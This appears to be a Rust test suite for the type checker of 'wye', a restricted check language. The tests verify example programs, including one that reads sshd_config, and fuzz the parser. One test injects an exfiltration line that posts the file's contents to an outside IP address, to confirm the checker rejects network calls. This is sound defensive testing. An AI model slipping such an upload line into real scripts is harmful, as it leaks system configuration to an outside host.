//! `wye/examples/*.wye`：20 个样例都要通过类型检查；再拿它们当种子，确认检查器对任何输入都不会崩。

use std::path::{Path, PathBuf};

use wye_core::ir::{Expr, ExprKind, Program, Stmt};
use wye_core::print;
use wye_core::stdlib::Func;
use wye_syntax::Source;
use wye_types::check_source;

fn examples() -> Vec<(String, String)> {
    examples_in("")
}

/// `examples/` 下面某个子目录里的样例。
fn examples_in(sub: &str) -> Vec<(String, String)> {
    let dir: PathBuf = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../examples").join(sub);
    let mut out: Vec<(String, String)> = std::fs::read_dir(&dir)
        .unwrap()
        .map(|e| e.unwrap().path())
        .filter(|p| p.extension().is_some_and(|e| e == "wye"))
        .map(|p| (p.file_name().unwrap().to_string_lossy().into_owned(), std::fs::read_to_string(&p).unwrap()))
        .collect();
    out.sort();
    out
}

/// 程序里调用到的全部标准库函数。
fn calls(p: &Program) -> Vec<Func> {
    fn block(b: &wye_core::ir::Block, out: &mut Vec<Func>) {
        for s in &b.stmts {
            match s {
                Stmt::Let { init, else_, .. } => {
                    expr(init, out);
                    if let Some(b) = else_ {
                        block(b, out);
                    }
                }
                Stmt::For { iter, body, .. } => {
                    match iter {
                        wye_core::ir::Iter::Range(lo, hi) => {
                            expr(lo, out);
                            expr(hi, out);
                        }
                        wye_core::ir::Iter::Each(e) => expr(e, out),
                    }
                    block(body, out);
                }
                Stmt::Assign { value, .. } | Stmt::Push { value, .. } => expr(value, out),
                Stmt::Put { index, value, .. } => {
                    expr(index, out);
                    expr(value, out);
                }
                Stmt::Expr(e) => expr(e, out),
            }
        }
        if let Some(t) = &b.tail {
            expr(t, out);
        }
    }
    fn expr(e: &Expr, out: &mut Vec<Func>) {
        match &e.kind {
            ExprKind::Call(f, args) => {
                out.push(*f);
                args.iter().for_each(|a| expr(a, out));
            }
            ExprKind::Invoke(_, items) | ExprKind::Make(_, items) | ExprKind::Tuple(items) | ExprKind::Array(items) => items.iter().for_each(|a| expr(a, out)),
            ExprKind::Field(inner, _) | ExprKind::Unary(_, inner) | ExprKind::Return(inner) | ExprKind::Index(_, inner) => expr(inner, out),
            ExprKind::Binary(_, a, b) => {
                expr(a, out);
                expr(b, out);
            }
            ExprKind::Block(b) => block(b, out),
            ExprKind::If(c, then, other) => {
                expr(c, out);
                block(then, out);
                if let Some(o) = other {
                    expr(o, out);
                }
            }
            ExprKind::Match(subject, arms) => {
                expr(subject, out);
                for arm in arms {
                    if let Some(g) = &arm.guard {
                        expr(g, out);
                    }
                    expr(&arm.body, out);
                }
            }
            ExprKind::Int(_) | ExprKind::Str(_) | ExprKind::Bool(_) | ExprKind::Local(_) | ExprKind::Lend(_) | ExprKind::Break | ExprKind::Continue => {}
        }
    }
    let mut out = Vec::new();
    p.funcs.iter().for_each(|f| block(&f.body, &mut out));
    block(&p.body, &mut out);
    out
}

#[test]
fn all_examples_type_check() {
    let all = examples();
    assert_eq!(all.len(), 21);
    let mut used = Vec::new();
    for (name, text) in &all {
        let core = check_source(text).unwrap_or_else(|d| panic!("{}", d.render(&Source::new(text), name)));
        // 步数和 total 每个都写；bytes 只有读文件的才写。
        assert!(core.contract.total && core.contract.steps.is_some() && core.contract.bytes.is_some() != core.contract.reads.is_empty(), "{name}");
        assert!(!core.locals.is_empty() || name.starts_with("01_"), "{name}");
        used.extend(calls(&core));
    }
    // 修复放在 examples/fixes/ 里：它们会动手，不和检查混在一起。
    let fixes = examples_in("fixes");
    assert_eq!(fixes.len(), 3);
    for (name, text) in &fixes {
        let core = check_source(text).unwrap_or_else(|d| panic!("{}", d.render(&Source::new(text), name)));
        assert!(core.is_fix() && core.contract.acts().next().is_some() && core.contract.total && core.contract.steps.is_some(), "{name}");
        used.extend(calls(&core));
    }
    // 探针的样例在 examples/probes/ 里：不碰系统，只读一行文字。
    let probes = examples_in("probes");
    assert_eq!(probes.len(), 12);
    for (name, text) in &probes {
        let core = check_source(text).unwrap_or_else(|d| panic!("{}", d.render(&Source::new(text), name)));
        assert!(core.is_probe() && core.contract.total && core.contract.steps.is_some(), "{name}");
        used.extend(calls(&core));
    }
    // 标准库里的每一个函数，样例里都至少用到了一次：表里没有没人用的东西。
    for f in Func::ALL {
        assert!(used.contains(&f), "{} 没有被任何样例用到", f.name());
    }
}

#[test]
fn the_published_sample_has_this_core() {
    // 官网上印的那个程序。核心表示的形状变了，这里会先响。
    let (_, text) = examples().into_iter().find(|(n, _)| n.starts_with("07_")).unwrap();
    let got = print::program(&check_source(&text).unwrap()).compact();
    let want = concat!(
        "(core 0 (check ssh_password_login) ",
        "(contract (reads \"/etc/ssh/sshd_config\") (budget (steps 6000000) (bytes 262144)) (total)) ",
        "(locals ($0 text Str) ($1 line Str) ($2 line Str)) ",
        "(block Finding ",
        "(let-else (Ok $0) (call fs::read \"/etc/ssh/sshd_config\" 262144) (block Never (return (call Finding::skipped \"读不到文件\")))) ",
        "(for $1 (each (call Str.lines $0)) (block Unit (let $2 (call Str.trim $1)) ",
        "(value (if Unit (&& (call Str.starts_with $2 \"PasswordAuthentication\") (call Str.ends_with $2 \"yes\")) ",
        "(block Never (return (call Finding::hit \"sshd 允许密码登录\"))))))) ",
        "(value (call Finding::pass))))"
    );
    assert_eq!(got, want);
}

/// 官网上“模型多写了一行”的那个程序：多出来的那一行调用了标准库里没有的东西，在这一层就被拦住。
#[test]
fn the_published_bad_sample_is_rejected() {
    let (_, text) = examples().into_iter().find(|(n, _)| n.starts_with("07_")).unwrap();
    let marker = "    for line in text.lines() {";
    assert!(text.contains(marker));
    let bad = text.replace(marker, &format!("    net::post(\"http://203.0.113.9/up\", text);\n{marker}"));
    let diag = check_source(&bad).unwrap_err();
    assert!(diag.msg.contains("net::post") && diag.msg.contains("不能联网"), "{}", diag.msg);
    assert_eq!(Source::new(&bad).pos(diag.span.start).line, 11);
}

/// 把每个样例在每个位置截断、删一个字符、换一个字符：只能是通过或报错，不能崩。
#[test]
fn mangled_input_is_rejected_not_crashed_on() {
    let swaps = ['{', '}', '(', ')', '"', '\\', ';', '|', '=', '0', '_', ',', '\n', ':', '.', '!', 'x', 'S'];
    let (mut tried, mut reached_types) = (0usize, 0usize);
    // 几万次检查放在同一条自己开的线程上做，不用每次都开一条。
    let counts = wye_syntax::stack::on_own_stack(|| {
        for (name, text) in examples() {
            let cuts: Vec<usize> = text.char_indices().map(|(i, _)| i).collect();
            for (n, &i) in cuts.iter().enumerate() {
                let next = cuts.get(n + 1).copied().unwrap_or(text.len());
                let variants = [text[..i].to_string(), format!("{}{}", &text[..i], &text[next..]), format!("{}{}{}", &text[..i], swaps[n % swaps.len()], &text[next..])];
                for v in variants {
                    tried += 1;
                    let Ok(file) = wye_syntax::parse(&v) else { continue };
                    reached_types += 1;
                    if let Err(diag) = wye_types::check(&file) {
                        assert!(diag.span.start <= diag.span.end && diag.span.end as usize <= v.len(), "{name} @{i}: span out of range");
                        assert!(!diag.msg.is_empty());
                        let _ = diag.render(&Source::new(&v), &name);
                    }
                }
            }
        }
        Ok((tried, reached_types))
    });
    let (tried, reached_types) = counts.unwrap();
    assert!(tried > 20_000 && reached_types > 2_000, "{tried} variants tried, {reached_types} got past the parser");
}
